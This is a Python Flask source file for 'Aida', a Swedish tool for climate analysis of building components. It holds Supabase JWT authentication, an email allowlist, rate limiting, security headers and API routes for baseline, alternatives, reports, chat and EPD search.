"""Aida Web UI. Flask app with split chat/results layout."""

from __future__ import annotations

import json
import logging
import os
import sys
import threading
import time
from datetime import UTC, datetime
from functools import wraps
from pathlib import Path
from urllib.error import HTTPError, URLError
from urllib.parse import urlencode
from urllib.request import Request, urlopen

from flask import Flask, Response, jsonify, render_template_string, request

# Add src to path
sys.path.insert(0, os.path.join(os.path.dirname(__file__), '..', '..'))

import anthropic

from aida import knowledge, riktlinjekrav
from aida.agents.aggregate import compute_aggregate
from aida.agents.alternatives import find_alternatives
from aida.agents.baseline import calculate_baseline
from aida.agents.intake import run_intake
from aida.agents.report import generate_report_markdown
from aida.anlaggning import flag as anlaggning_flag
from aida.anlaggning import web as anlaggning_web
from aida.data.gwp_ghg import ghg_for
from aida.errors import UserFacingError
from aida.llm_json import ModelOutputError
from aida.models import Baseline, Project, Selections

logger = logging.getLogger(__name__)

# Timeout errors to catch from Anthropic SDK
_TIMEOUT_ERRORS = (anthropic.APITimeoutError, TimeoutError)


def step_failed(exc: Exception, step: str):
    """Turn an unexpected step failure into something a building manager can act
    on, and keep the detail in the server log.

    Raw exception text used to go straight to the chat window. Sara's June test
    run died on "Fel: Expecting value: line 1 column 4 (char 3)", which says
    nothing about what to do next. Anything unrecognised now reads as a plain
    Swedish sentence; the traceback (and, for ModelOutputError, the raw model
    output) lands in the log instead.
    """
    if isinstance(exc, UserFacingError):
        logger.warning("%s: %s", step, exc)
        return jsonify({'error': str(exc)}), exc.status_code
    if isinstance(exc, ModelOutputError):
        logger.error("%s: unreadable model output: %s | raw=%r", step, exc, exc.raw[:2000])
        return jsonify({
            'error': f'Aida kunde inte tolka svaret från modellen under {step}. '
                     'Försök igen, det brukar gå igenom vid nästa försök.'
        }), 502
    logger.exception("%s failed", step)
    return jsonify({
        'error': f'Något gick fel under {step}. Försök igen. '
                 'Står felet kvar, hör av dig så tittar vi i loggarna.'
    }), 500

app = Flask(__name__)

# Request bodies are JSON only: files go from the browser straight to Supabase
# Storage (see ATTACH_BUCKET in the page), because Vercel caps a function's
# request body at 4.5 MB. The cap sits at that ceiling rather than below it:
# every save sends the whole analysis, nothing measures how large a real one
# gets, and a lower cap could start refusing a colleague's save. What it adds is
# a limit that holds on any host, not only on Vercel, answered as JSON (below)
# instead of a platform error page. Review S10, 2026-09-30.
app.config['MAX_CONTENT_LENGTH'] = int(4.5 * 1024 * 1024)


@app.errorhandler(413)
def _too_large(exc):
    if request.path.startswith('/api/'):
        return jsonify({'error': 'Det som skickades är för stort för servern. '
                                 'Hör av dig så tittar vi på det.'}), 413
    return exc


@app.errorhandler(UserFacingError)
def _user_facing_error(exc: UserFacingError):
    """A UserFacingError that no route caught (the analyses routes let the
    database errors from supabase_request through) is answered like step_failed
    answers one: JSON with its own message and status."""
    logger.warning("%s %s: %s", request.method, request.path, exc)
    return jsonify({'error': str(exc)}), exc.status_code


@app.errorhandler(500)
def _internal_error(exc):
    """JSON for the API, so the browser's error handling can read it. Pages keep
    Flask's default."""
    if request.path.startswith('/api/'):
        return jsonify({'error': 'Något gick fel på servern. Försök igen om en stund.'}), 500
    return exc

# Supabase is the only login. The legacy shared-password login (/login,
# AIDA_PASSWORD) was removed 2026-09-27 on Henric's decision: it granted no
# access in production, but /login still confirmed whether a guess was right.
# The Flask session is no longer used, so there is no cookie signing key.
#
# The legacy HS256 JWT secret is deliberately not read (removed 2026-09-30,
# review S2). It belongs to the whole Supabase project, which AIda shares with
# PAC and Zaid, so anyone holding it could mint a token with any user id and
# any email and walk past the allowlist here. Logins are signed with the
# project's ES256 key and checked against its public JWKS. A token in any other
# algorithm is settled by Supabase's own /auth/v1/user, which answers with the
# email of a real account rather than whatever the token claims.
SUPABASE_URL = os.environ.get('SUPABASE_URL', '').strip()
SUPABASE_ANON_KEY = os.environ.get('SUPABASE_ANON_KEY', '').strip()

try:
    import jwt as pyjwt
    from jwt import PyJWKClient
except ImportError:
    pyjwt = None
    PyJWKClient = None

# JWKS client for ES256 token verification (cached, Supabase default since 2026)
_jwks_client = None


def _get_jwks_client():
    global _jwks_client
    if _jwks_client is None and PyJWKClient and SUPABASE_URL:
        _jwks_client = PyJWKClient(f"{SUPABASE_URL}/auth/v1/.well-known/jwks.json")
    return _jwks_client


def get_user_claims():
    """Verify the Supabase JWT and return its claims, or None.

    Returns a dict with at least 'sub' and, when the token carries it,
    'email'. The email is what the allowlist gate needs — the user id of a
    self-registered account tells you nothing about whether that account
    should exist.
    """
    if not pyjwt or not SUPABASE_URL:
        return None
    auth_header = request.headers.get('Authorization', '')
    if not auth_header.startswith('Bearer '):
        return None
    token = auth_header[7:]

    # Garbage never leaves the process. Until 2026-09-26 any string after
    # "Bearer " ended in a blocking 5 s call to Supabase's /auth/v1/user before
    # the 401, so anyone could make every request cost us an outbound call
    # (Fable audit 2026-07-19, P3 #5). A token that is not structurally a JWT
    # (three segments, a readable header naming an algorithm) is refused here.
    if len(token) > 8192 or token.count('.') != 2:
        return None
    try:
        header = pyjwt.get_unverified_header(token)
    except Exception:
        return None
    alg = header.get('alg') if isinstance(header, dict) else None
    if not alg or alg == 'none':
        return None

    # Set when local verification failed for a reason Supabase's own endpoint
    # could still settle (a key we do not have, an algorithm we do not check,
    # HS256 included). A token whose signature, expiry or audience was checked
    # and found wrong is not asked about again.
    key_unknown = alg != 'ES256'

    # Try ES256 via JWKS first (Supabase default since 2024)
    jwks = _get_jwks_client()
    if jwks and alg == 'ES256':
        try:
            signing_key = jwks.get_signing_key_from_jwt(token)
        except Exception as e:
            app.logger.debug("ES256 key lookup failed: %s", e)
            key_unknown = True
        else:
            try:
                payload = pyjwt.decode(
                    token, signing_key.key,
                    algorithms=['ES256'], audience='authenticated'
                )
                if payload.get('sub'):
                    return payload
            except Exception as e:
                app.logger.debug("ES256 JWKS validation failed: %s", e)
    elif alg == 'ES256':
        key_unknown = True

    if not key_unknown:
        return None

    # Last resort: verify token via Supabase auth API (handles any algorithm)
    try:
        resp = urlopen(
            Request(
                f"{SUPABASE_URL}/auth/v1/user",
                headers={
                    'apikey': SUPABASE_ANON_KEY,
                    'Authorization': f'Bearer {token}',
                },
            ),
            timeout=5,
        )
        user_data = json.loads(resp.read().decode())
        uid = user_data.get('id')
        if uid:
            app.logger.info("Token validated via Supabase /auth/v1/user fallback")
            return {'sub': uid, 'email': user_data.get('email')}
    except Exception as e:
        app.logger.debug("Supabase /auth/v1/user fallback failed: %s", e)

    return None


def get_user_from_token():
    """Extract user_id from Supabase JWT in Authorization header."""
    claims = get_user_claims()
    return claims.get('sub') if claims else None


def _parse_allowlist(raw):
    return {e.strip().lower() for e in raw.split(',') if e.strip()}


ALLOWED_EMAILS = _parse_allowlist(os.environ.get('AIDA_ALLOWED_EMAILS', ''))


def allowlist_missing():
    """True on Vercel when AIDA_ALLOWED_EMAILS is empty.

    That is the one configuration in which the gate below would admit every
    confirmed account in the shared Supabase project, and it has happened in
    production once already: the variable was simply never set. So a deployed
    AIda without a list refuses everyone (503) instead of serving everyone.
    Read per call, like the VERCEL check in require_auth, so tests can flip it.
    """
    return bool(os.environ.get('VERCEL')) and not ALLOWED_EMAILS


if allowlist_missing():
    logger.error("AIDA_ALLOWED_EMAILS is empty on Vercel: every API request "
                 "is refused with 503 until it is set")


def email_is_allowed(claims):
    """Whether these token claims may use the app.

    Supabase self-signup is a project-level setting outside this codebase,
    so the app cannot assume the account set is curated. This gate makes
    that moot: an account nobody invited gets a valid token and still
    reaches nothing. Hiding the "Skapa konto" link does NOT do this — the
    anon key is public in the page, so /auth/v1/signup stays reachable
    regardless of what the UI offers.

    Entries are whole addresses or a domain written as "@karlstad.se", which
    admits exactly that domain: not subdomains, not look-alikes.

    An empty AIDA_ALLOWED_EMAILS admits any authenticated user only off
    Vercel, so local development works without a list. On Vercel it admits
    nobody (see allowlist_missing).
    """
    if not ALLOWED_EMAILS:
        return not os.environ.get('VERCEL')
    email = (claims.get('email') or '').strip().lower()
    local, _, domain = email.partition('@')
    if not local or not domain or '@' in domain:
        return False
    return email in ALLOWED_EMAILS or '@' + domain in ALLOWED_EMAILS


def supabase_request(method, path, data=None, token=None, params=None, prefer=None):
    """Make a request to Supabase REST API (PostgREST).

    `prefer` replaces the default Prefer header. Used for upserts, which need
    `resolution=merge-duplicates` on top of the representation the callers here
    already expect back.
    """
    url = f"{SUPABASE_URL}/rest/v1/{path}"
    if params:
        url += '?' + urlencode(params)
    headers = {
        'apikey': SUPABASE_ANON_KEY,
        'Content-Type': 'application/json',
        'Prefer': prefer or 'return=representation',
    }
    if token:
        headers['Authorization'] = f'Bearer {token}'
    body = json.dumps(data).encode() if data else None
    req = Request(url, data=body, headers=headers, method=method)
    # Every failure becomes a UserFacingError, which the error handler below
    # answers as JSON. A bare exception here used to reach the client as Flask's
    # HTML error page, and the save indicator read that as a successful save.
    try:
        with urlopen(req, timeout=30) as resp:
            resp_data = resp.read().decode()
            return json.loads(resp_data) if resp_data else None
    except HTTPError as e:
        error_body = e.read().decode()
        # Log the full Supabase error server-side, but don't leak schema/RLS
        # details to the client.
        logger.warning("Supabase error %s: %s", e.code, error_body)
        if e.code in (401, 403):
            raise UserFacingError('Inloggningen har gått ut. Ladda om sidan och logga in igen.',
                                  status_code=401) from e
        raise UserFacingError(f'Databasen svarade med ett fel ({e.code}). Försök igen om en stund.',
                              status_code=502) from e
    except (URLError, TimeoutError, OSError) as e:
        logger.warning("Supabase unreachable: %s", e)
        raise UserFacingError('Kunde inte nå databasen. Försök igen om en stund.',
                              status_code=503) from e


def _authenticate():
    """The login and allowlist gates both decorators share.

    Returns None and sets request.user_id when the caller may proceed,
    otherwise the response to send. One function because the two decorators
    used to repeat this block line for line (review D8), and an allowlist
    change made in one of them would have left the other open.
    """
    if allowlist_missing():
        app.logger.error("AIDA_ALLOWED_EMAILS is empty on Vercel; refused %s", request.path)
        return jsonify({
            'error': 'AIda är inte färdigkonfigurerad: listan över vilka konton som får '
                     'använda den saknas. Hör av dig till den som förvaltar AIda.'
        }), 503
    claims = get_user_claims()
    if not claims:
        return jsonify({'error': 'Ej inloggad'}), 401
    if not email_is_allowed(claims):
        app.logger.warning(
            "Blocked non-allowlisted user: %s", claims.get('email')
        )
        return jsonify({'error': 'Kontot saknar behörighet'}), 403
    request.user_id = claims['sub']
    return None


def require_auth(f):
    """Login and allowlist for the endpoints that compute, most of them with
    LLM tokens. Without Supabase it passes through locally and refuses on
    Vercel."""
    @wraps(f)
    def decorated(*args, **kwargs):
        if SUPABASE_URL:
            denied = _authenticate()
            return denied if denied is not None else f(*args, **kwargs)
        # Supabase is not configured. In a serverless (production) deploy that
        # means the LLM-cost endpoints would be public — fail closed. Locally,
        # keep the no-auth convenience.
        if os.environ.get('VERCEL'):
            return jsonify({'error': 'Autentisering ej konfigurerad'}), 503
        return f(*args, **kwargs)
    return decorated


# An empty value (a copied .env.example line) means the default, not int('').
RATE_LIMIT_PER_MIN = int(os.environ.get('AIDA_RATE_LIMIT_PER_MIN') or '15')
RATE_LIMIT_PER_DAY = int(os.environ.get('AIDA_RATE_LIMIT_PER_DAY') or '150')

# {caller_key: [monotonic timestamps]}, trimmed on each check.
_rate_hits: dict[str, list[float]] = {}
_rate_lock = threading.Lock()


def _rate_limit_key():
    """Who to count against. User id when known, else client IP."""
    uid = getattr(request, 'user_id', None)
    if uid:
        return f"u:{uid}"
    fwd = request.headers.get('X-Forwarded-For', '')
    ip = fwd.split(',')[0].strip() or request.remote_addr or 'unknown'
    return f"ip:{ip}"


def _check_rate_limit(key):
    """Sliding-window check. Returns retry-after seconds, or None if allowed.

    Deliberately in-process. On Vercel each warm instance keeps its own
    counters, so this is a *cost guard*, not a security boundary: a caller
    spread across N instances gets up to N times the quota. It still caps
    the runaway case this exists for — one client looping a chat endpoint —
    and it costs no external dependency. A hard per-user quota needs
    durable storage (a Supabase table keyed on user id); worth doing if the
    app ever opens beyond a known set of users.
    """
    now = time.monotonic()
    with _rate_lock:
        hits = [t for t in _rate_hits.get(key, []) if now - t < 86400]
        recent = [t for t in hits if now - t < 60]
        if len(recent) >= RATE_LIMIT_PER_MIN:
            _rate_hits[key] = hits
            return max(1, int(60 - (now - recent[0])))
        if len(hits) >= RATE_LIMIT_PER_DAY:
            _rate_hits[key] = hits
            return max(1, int(86400 - (now - hits[0])))
        hits.append(now)
        _rate_hits[key] = hits

        # Opportunistic cleanup so idle callers do not accumulate forever.
        if len(_rate_hits) > 1000:
            for k in [k for k, v in _rate_hits.items()
                      if not v or now - v[-1] > 86400]:
                del _rate_hits[k]
    return None


def rate_limited(f):
    """Cap calls to endpoints that spend money on LLM tokens.

    Per caller, counted in requests, in process. Deliberately NOT a global
    spend cap: one was built and removed the same day (2026-08-31). A ceiling
    on total daily cost cannot tell "a stranger is hammering the app" from
    "four colleagues are testing it", and the second is what Aida exists for.
    Blocking the success case is worse than the risk it removes, especially
    since the OpenRouter key carries a hard monthly limit that stops runaway
    spending for real, and scripts/aida_budget_watch.py in the generalassistant
    repo warns while there is still month left to react in.

    Applied *inside* require_auth so the counter keys on the authenticated
    user where possible. Endpoints that only read or write rows are not
    wrapped — they are cheap, and throttling them would break the UI's
    normal save/load traffic.
    """
    @wraps(f)
    def decorated(*args, **kwargs):
        retry_after = _check_rate_limit(_rate_limit_key())
        if retry_after is not None:
            resp = jsonify({
                'error': 'För många anrop. Vänta en stund och försök igen.'
            })
            resp.status_code = 429
            resp.headers['Retry-After'] = str(retry_after)
            return resp
        return f(*args, **kwargs)
    return decorated


def require_supabase_auth(f):
    """Like require_auth, but the routes behind it read and write rows in
    Supabase, so there is no pass-through without it, not even locally."""
    @wraps(f)
    def decorated(*args, **kwargs):
        if not SUPABASE_URL:
            return jsonify({'error': 'Supabase ej konfigurerat'}), 501
        denied = _authenticate()
        return denied if denied is not None else f(*args, **kwargs)
    return decorated


@app.route('/')
def index():
    if SUPABASE_URL:
        html = render_template_string(HTML_TEMPLATE,
            supabase_url=SUPABASE_URL,
            supabase_anon_key=SUPABASE_ANON_KEY,
            has_supabase=True,
            method_md=knowledge.method_markdown())
    else:
        html = render_template_string(HTML_TEMPLATE,
            supabase_url='', supabase_anon_key='', has_supabase=False,
            method_md=knowledge.method_markdown())
    # Anläggningsläget (AIDA_ANLAGGNING=1 only): the project-type chooser is
    # appended, the building page itself is not edited. Off, the page is byte
    # for byte what it was (scripts/test_anlaggning_byggnad_oforandrad.py).
    if anlaggning_flag.enabled():
        html = anlaggning_web.add_chooser(html)
    return html


# Not for search engines. Henric's call, 2026-09-27: the link keeps working
# for anyone who has it, but AIda should not be findable, and registration is
# open. noindex only works if the crawler is allowed to fetch the page and
# read it — Google's own docs: "If a page is disallowed from crawling ...
# any information about indexing or serving rules will not be found and
# will therefore be ignored." A robots.txt Disallow was blocking exactly the
# request that would have delivered the noindex signal, so Google could
# still list the bare URL. robots.txt therefore allows everything; the real
# work is X-Robots-Tag (on every response, including JSON, which carries no
# meta tag of its own) and the meta tag in the page itself.
ROBOTS_TAG = 'noindex, nofollow'


@app.after_request
def _no_indexing(response):
    response.headers['X-Robots-Tag'] = ROBOTS_TAG
    return response


# Browser hardening on every response (review S5, 2026-09-30). There is no
# Content-Security-Policy yet, on purpose: the whole frontend is inline script
# and style in HTML_TEMPLATE, so a policy strict enough to matter needs nonces
# or hashes throughout, and a wrong one would break the page for the test
# group without a single failing test here.
SECURITY_HEADERS = {
    # A response is what its Content-Type says; nothing gets sniffed into a script.
    'X-Content-Type-Options': 'nosniff',
    # No other site can frame AIda and lay its own buttons over ours.
    'X-Frame-Options': 'DENY',
    # Other origins learn at most which site a link came from, never the path.
    'Referrer-Policy': 'strict-origin-when-cross-origin',
    # AIda uses none of these, so nothing running in the page may ask for them.
    'Permissions-Policy': 'camera=(), microphone=(), geolocation=(), payment=(), usb=()',
}


@app.after_request
def _security_headers(response):
    for name, value in SECURITY_HEADERS.items():
        response.headers[name] = value
    return response


@app.route('/robots.txt')
def robots_txt():
    return Response('User-agent: *\nAllow: /\n', mimetype='text/plain')


# There is no /docs route any more (removed 2026-09-30, review H8). It served
# docs/*.md without login, and since the deploy never synced docs/, production
# answered with a months-old copy of ARCHITECTURE.md and CHANGELOG.md, and any
# file that landed in the deploy repo's docs/ became a public page.


@app.route('/api/intake', methods=['POST'])
@require_auth
@rate_limited
def api_intake():
    data = request.json or {}
    description = data.get('description', '')
    if not description:
        return jsonify({'error': 'Beskrivning saknas'}), 400
    # A förfrågningsunderlag can be the project description (§14.6).
    blocks, _note, err = _attachment_blocks(data)
    if err:
        return err

    try:
        result = run_intake(description, attachments=blocks)
        return jsonify(result)
    except _TIMEOUT_ERRORS:
        return jsonify({'error': 'Analysen tog för lång tid. Försök igen.'}), 504
    except Exception as e:
        return step_failed(e, 'analysen av projektbeskrivningen')


@app.route('/api/baseline', methods=['POST'])
@require_auth
@rate_limited
def api_baseline():
    data = request.json or {}
    project_data = data.get('project')
    component_ids = data.get('component_ids')

    if not project_data:
        return jsonify({'error': 'Projekt saknas'}), 400

    try:
        project = Project.from_dict(project_data)

        # Partial rerun: filter the project to a subset of components before LLM matching.
        # An empty/missing component_ids means "all components" (full rerun, original behavior).
        if isinstance(component_ids, list) and component_ids:
            requested = set(component_ids)
            project.components = [c for c in project.components if c.id in requested]
            if not project.components:
                return jsonify({'error': 'Inga komponenter matchade angivna component_ids'}), 400

        baseline = calculate_baseline(project)
        return jsonify(baseline.to_dict())
    except _TIMEOUT_ERRORS:
        return jsonify({'error': 'Baslinjeberäkningen tog för lång tid. Försök igen.'}), 504
    except Exception as e:
        return step_failed(e, 'baslinjeberäkningen')


@app.route('/api/alternatives', methods=['POST'])
@require_auth
@rate_limited
def api_alternatives():
    data = request.json or {}
    project_data = data.get('project')
    baseline_data = data.get('baseline')
    component_ids = data.get('component_ids')

    if not project_data or not baseline_data:
        return jsonify({'error': 'Projekt eller baslinje saknas'}), 400

    try:
        project = Project.from_dict(project_data)
        baseline = Baseline.from_dict(baseline_data)

        # Partial rerun: filter both project and baseline to the requested subset.
        # find_alternatives iterates over baseline.components, so both must agree on which
        # components are in scope. Empty/missing list = all components (full rerun).
        if isinstance(component_ids, list) and component_ids:
            requested = set(component_ids)
            project_ids_before = {c.id for c in project.components}
            baseline_ids_before = {c.component_id for c in baseline.components}
            project.components = [c for c in project.components if c.id in requested]
            baseline.components = [c for c in baseline.components if c.component_id in requested]
            if not project.components:
                missing = sorted(requested - project_ids_before)
                return jsonify({'error': f'Komponent saknas i projektet: {missing}'}), 400
            if not baseline.components:
                missing = sorted(requested - baseline_ids_before)
                return jsonify({
                    'error': f'Komponent saknas i baslinjen: {missing}. Kör om baslinjen först.'
                }), 400

        user_feedback = data.get('user_feedback')
        # Components that already have alternatives in the browser: a rerun of
        # those answers with alternatives, never with a question.
        raw_settled = data.get('no_question_ids')
        no_questions = {str(c) for c in raw_settled} if isinstance(raw_settled, list) else set()
        result = find_alternatives(project, baseline, user_feedback=user_feedback,
                                   no_questions=no_questions)
        return jsonify(result.to_dict())
    except _TIMEOUT_ERRORS:
        return jsonify({'error': 'Alternativanalysen tog för lång tid. Försök igen, eller minska antal komponenter.'}), 504
    except Exception as e:
        return step_failed(e, 'alternativsökningen')


@app.route('/api/aggregate', methods=['POST'])
@require_auth
def api_aggregate():
    from aida.overrides import apply_to_selections_payload

    data = request.json or {}
    try:
        project = Project.from_dict(data.get('project', {}))
        # Laid on before the model classes are built, because Selections.from_dict
        # drops keys it does not know and an override that vanished here would
        # produce a total that quietly disagrees with the sheet on screen.
        payload = apply_to_selections_payload(data.get('selections', {}), data.get('overrides'))
        selections = Selections.from_dict(payload)
        baseline = data.get('baseline') if isinstance(data.get('baseline'), dict) else None
        result = compute_aggregate(project, selections, baseline)
        return jsonify(result.to_dict())
    except Exception as e:
        return step_failed(e, 'sammanställningen')


@app.route('/api/report', methods=['POST'])
@require_auth
@rate_limited
def api_report():
    from aida.agents.aggregate import fill_default_selections
    from aida.overrides import apply_to_selections_payload

    data = request.json or {}
    try:
        project = Project.from_dict(data.get('project', {}))
        overrides = data.get('overrides') or {}
        baseline = data.get('baseline') if isinstance(data.get('baseline'), dict) else None
        # A component without a choice counts as its baseline, marked as such.
        payload = fill_default_selections(data.get('selections', {}), project, baseline)
        payload = apply_to_selections_payload(payload, overrides)
        selections = Selections.from_dict(payload)
        if not selections.components:
            return jsonify({'error': 'Inga komponenter att rapportera'}), 400
        # The overrides go in twice on purpose: once folded into the figures, so
        # every total is the one on screen, and once as a list, so the report can
        # say which numbers are not Aida's own. Word gets nothing but the
        # markdown, so a marking that is not in the text does not exist.
        alternatives = data.get('alternatives') if isinstance(data.get('alternatives'), dict) else None
        markdown = generate_report_markdown(
            project, selections, overrides=data.get('overrides'), baseline=baseline,
            alternatives=alternatives,
        )
        return jsonify({'markdown': markdown})
    except _TIMEOUT_ERRORS:
        return jsonify({'error': 'Rapportgenereringen tog för lång tid. Försök igen.'}), 504
    except Exception as e:
        return step_failed(e, 'rapportgenereringen')


@app.route('/api/report/life-cycle', methods=['POST'])
@require_auth
def api_report_life_cycle():
    """The optional section (DECISIONS 19), computed when the box is ticked. No
    model call: the rest of the report does not have to be written again."""
    from aida.agents.aggregate import fill_default_selections
    from aida.agents.report import life_cycle_markdown
    from aida.overrides import apply_to_selections_payload

    data = request.json or {}
    try:
        project = Project.from_dict(data.get('project', {}))
        baseline = data.get('baseline') if isinstance(data.get('baseline'), dict) else None
        payload = fill_default_selections(data.get('selections', {}), project, baseline)
        payload = apply_to_selections_payload(payload, data.get('overrides') or {})
        selections = Selections.from_dict(payload)
        if not selections.components:
            return jsonify({'error': 'Inga komponenter att räkna på'}), 400
        return jsonify({'markdown': life_cycle_markdown(project, selections, baseline)})
    except Exception as e:
        return step_failed(e, 'avsnittet om transport, byggplats och rivning')


@app.route('/api/report/docx', methods=['POST'])
@require_auth
def api_report_docx():
    """Convert markdown report to .docx and return as download."""
    data = request.json or {}
    markdown = data.get('markdown', '')
    if not markdown:
        return jsonify({'error': 'Markdown saknas'}), 400
    return _docx_response(markdown, 'Aida_rapport', 'Word-exporten')


@app.route('/api/sheet/docx', methods=['POST'])
@require_auth
def api_sheet_docx():
    """The open sheet in Chatt as a Word document (§13.8), written from the sheet
    and from the calculation as the browser shows it, overrides included."""
    from aida.sheet_export import sheet_markdown

    data = request.json or {}
    if not isinstance(data.get('sheet'), dict):
        return jsonify({'error': 'Bladet saknas'}), 400
    try:
        markdown = sheet_markdown(data['sheet'], data.get('state'))
    except Exception as e:
        return step_failed(e, 'Word-exporten av bladet')
    return _docx_response(markdown, 'Aida_blad', 'Word-exporten av bladet')


def _docx_response(markdown: str, stem: str, step: str):
    """One converter for the report and the sheet, so both leave Aida alike."""
    from datetime import date

    try:
        from aida.docx_export import markdown_to_docx
        body = markdown_to_docx(markdown)
    except ImportError:
        return jsonify({'error': 'python-docx är inte installerat på servern'}), 500
    except Exception as e:
        return step_failed(e, step)
    filename = f"{stem}_{date.today().strftime('%Y-%m-%d')}.docx"
    return Response(
        body,
        mimetype='application/vnd.openxmlformats-officedocument.wordprocessingml.document',
        headers={'Content-Disposition': f'attachment; filename={filename}'},
    )


@app.route('/api/route', methods=['POST'])
@require_auth
@rate_limited
def api_route():
    """Intent router (orchestration increment 1).

    Classifies the message and, when it is an advisory question, answers it in the
    same call without touching analysis state. The frontend calls this BEFORE its
    own flow switch: an advisory reply is rendered and stops; new_project and
    flow_action fall through to the existing flow.

    Request:  {message, history?, project?, baseline?, alternatives?, selections?, sheet?, pending_questions?}
    Response: {intent: 'advisory_question', reply, state_updates, ...} | {intent: 'new_project'|'flow_action'}

    `sheet` comes only from Chatt, and with it the answer is written to the
    sheet (§13.7). The project is never touched either way.
    """
    from aida.agents.orchestrator import route

    data = request.json or {}
    message = (data.get('message') or '').strip()
    if not message:
        return jsonify({'error': 'Meddelande saknas'}), 400
    blocks, note, err = _attachment_blocks(data)
    if err:
        return err
    try:
        result = route(
            message=message,
            history=data.get('history', []),
            project=data.get('project'),
            baseline=data.get('baseline'),
            alternatives=data.get('alternatives'),
            selections=data.get('selections'),
            attachments=blocks,
            attachment_note=note,
            sheet=data.get('sheet'),
            pending_questions=data.get('pending_questions') if isinstance(data.get('pending_questions'), list) else None,
        )
        return jsonify(result)
    except _TIMEOUT_ERRORS:
        return jsonify({'error': 'Routern svarade inte i tid. Försök igen.'}), 504
    except Exception as e:
        app.logger.exception("route failed")
        return step_failed(e, 'tolkningen av ditt meddelande')


def _attachment_blocks(data):
    """The files a turn carries, as content blocks (orchestration §14.4).

    Returns (blocks, note, None), or (None, None, response) when the files
    cannot be used. `note` names the files for the intent classifier. Every
    model-facing endpoint calls this, so "Aida remembers the file" holds
    whichever branch the message ends up in.
    """
    from aida import attachments as att

    refs = data.get('attachments')
    if not refs:
        return [], '', None
    if not SUPABASE_URL:
        # No Storage without Supabase, and no inline fallback on purpose: a
        # second path is one that only ever runs locally (§14.3).
        return None, None, (jsonify({'error': 'Bilagor kräver ett konto.'}), 400)
    token = request.headers.get('Authorization', '').replace('Bearer ', '')
    try:
        validated = att.validate_refs(refs, getattr(request, 'user_id', None))
        blocks = att.load_blocks(
            validated, att.storage_fetcher(SUPABASE_URL, SUPABASE_ANON_KEY, token))
    except att.AttachmentError as e:
        return None, None, (jsonify({'error': e.message}), e.status)
    return blocks, att.names_note(validated), None


@app.route('/api/attachments/check', methods=['POST'])
@require_auth
@rate_limited
def api_attachment_check():
    """Read one file right after upload, before anyone asks about it.

    A broken Excel or a 140-page PDF is then refused while the user is still
    looking at the file, instead of three messages later as a failed answer.
    Returns what the chat should say about it: pages, and the truncation note
    when the text was cut. Warms the per-process cache as a side effect.

    Rate limited although no model runs: it downloads and parses up to 20 MB.
    """
    from aida import attachments as att

    if not SUPABASE_URL:
        return jsonify({'error': 'Bilagor kräver ett konto.'}), 400
    data = request.json or {}
    token = request.headers.get('Authorization', '').replace('Bearer ', '')
    try:
        [ref] = att.validate_refs([data.get('attachment')], getattr(request, 'user_id', None))
        info = att.inspect(ref, att.storage_fetcher(SUPABASE_URL, SUPABASE_ANON_KEY, token))
    except att.AttachmentError as e:
        return jsonify({'error': e.message}), e.status
    return jsonify({'ok': True, 'kind': ref['kind'], **info})


@app.route('/api/chat', methods=['POST'])
@require_auth
@rate_limited
def api_chat():
    """Conversational endpoint with tool-use.

    Request:
      {
        message: str,
        history: [{role, content}],
        project?: Project,
        baseline?: Baseline,
        alternatives?: AlternativesResult,
        selections?: {component_id: Selection}
      }

    Response:
      {
        reply: str,
        state_updates?: {project?, baseline?, alternatives?, selections?},
        tool_calls?: [...]
      }
    """
    from aida.agents.chat_agent import run_chat_agent

    data = request.json or {}
    blocks, _note, err = _attachment_blocks(data)
    if err:
        return err
    try:
        result = run_chat_agent(
            message=data.get('message', ''),
            history=data.get('history', []),
            project=data.get('project'),
            baseline=data.get('baseline'),
            alternatives=data.get('alternatives'),
            selections=data.get('selections'),
            overrides=data.get('overrides'),
            as_built=data.get('as_built'),
            epd_resolver=resolve_epd,
            attachments=blocks,
            sheet=data.get('sheet'),
            mode=data.get('mode'),
        )
        return jsonify(result)
    except _TIMEOUT_ERRORS:
        return jsonify({'error': 'Chatten svarade inte i tid. Försök igen.'}), 504
    except Exception as e:
        app.logger.exception("chat_agent failed")
        return step_failed(e, 'chatt-svaret')


# Tools a cell may reach. Deliberately not the whole HANDLERS table: rerun_baseline
# and rerun_alternatives exist to let the *model* queue work, and exposing them
# here would let a crafted request ask for a full recompute of everything, which
# is the one operation that costs every other component its choices.
_CELL_TOOLS = ('update_component', 'add_component', 'remove_component', 'select_alternative',
               'set_override', 'clear_override', 'set_as_built', 'bind_epd')


# One client for the whole process. The index is 5.8 MB of JSON and the client
# memoises it per instance, so building a new one per request would re-parse it
# every time somebody types a letter in the match field.
_epd_client = None
_epd_client_lock = threading.Lock()


def _get_epd_client():
    global _epd_client
    if _epd_client is None:
        with _epd_client_lock:
            if _epd_client is None:
                from aida.data.environdec_client import EnvirondecClient
                _epd_client = EnvirondecClient()
    return _epd_client


# Declarations from registers Environdec does not carry. Forbo publishes through
# EPD Norge and UL Environment, JELD-WEN through EPD Hub, so a search of the
# Environdec index alone returns nothing for Marmoleum or Swedoor -- the first
# two things a Karlstad byggledare types. `external_epds.json` is the file where
# those are entered by hand; adding a product is a row there and nothing else.
_EXTERNAL_EPD_PATH = Path(__file__).resolve().parent.parent / 'data' / 'external_epds.json'
_external_epds_cache = None
_external_epds_lock = threading.Lock()


def _external_epds() -> list[dict]:
    """The hand-entered declarations, read once per process.

    Failing to read the file is not an error worth refusing a search over: the
    Environdec hits are still worth showing. It is worth a log line, because the
    silent version of this is a search that quietly stops finding Marmoleum
    again and looks exactly like the day before the fix.
    """
    global _external_epds_cache
    if _external_epds_cache is None:
        with _external_epds_lock:
            if _external_epds_cache is None:
                try:
                    with open(_EXTERNAL_EPD_PATH, encoding='utf-8') as f:
                        _external_epds_cache = [r for r in json.load(f) if r.get('uuid')]
                except (OSError, json.JSONDecodeError, TypeError) as e:
                    logger.error("Kunde inte läsa externa EPD:er: %s", e)
                    _external_epds_cache = []
    return _external_epds_cache


def _search_external_epds(query: str, limit: int) -> list[dict]:
    """Substring match over name and owner, which is all eleven rows need.

    No ranking and no fuzziness on purpose. The list is tens of rows, entered by
    us, and every term a user would reach for ("Marmoleum", "Forbo", "Swedoor")
    is literally in the name or the owner. A scorer here would be machinery
    guarding a decision that has not been reached yet.
    """
    q = query.strip().lower()
    if not q:
        return []
    return [r for r in _external_epds()
            if q in (r.get('name') or '').lower()
            or q in (r.get('owner') or '').lower()][:limit]


def _external_epd_by_id(epd_id: str) -> dict | None:
    for r in _external_epds():
        if r.get('uuid') == epd_id:
            return r
    return None


